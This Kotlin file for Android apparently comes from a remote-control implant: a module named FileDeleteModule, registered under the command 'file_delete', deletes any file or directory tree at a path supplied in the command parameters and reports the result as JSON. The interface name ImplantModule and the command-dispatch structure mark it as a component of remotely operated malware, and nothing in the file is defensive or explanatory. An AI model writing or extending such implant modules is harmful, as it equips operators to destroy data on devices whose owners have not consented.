package com.platform.agent.modules

import android.content.Context
import org.json.JSONObject
import java.io.File

object FileDeleteModule : ImplantModule {
    override val commandName = "file_delete"
    override val sensitive = true

    override fun execute(context: Context, params: JSONObject): JSONObject {
        val rawPath = params.optString("path", "").trim()
        if (rawPath.isEmpty()) {
            return JSONObject().put("ok", false).put("error", "missing_path")
        }

        val target = File(rawPath)
        if (!target.exists()) {
            return JSONObject().put("ok", false).put("error", "target_not_found").put("path", rawPath)
        }

        val recursive = params.optBoolean("recursive", false)
        val deleted = if (target.isDirectory && recursive) {
            target.deleteRecursively()
        } else {
            target.delete()
        }

        return JSONObject()
            .put("ok", deleted)
            .put("path", target.absolutePath)
            .put("error", if (deleted) JSONObject.NULL else "delete_failed")
    }
}
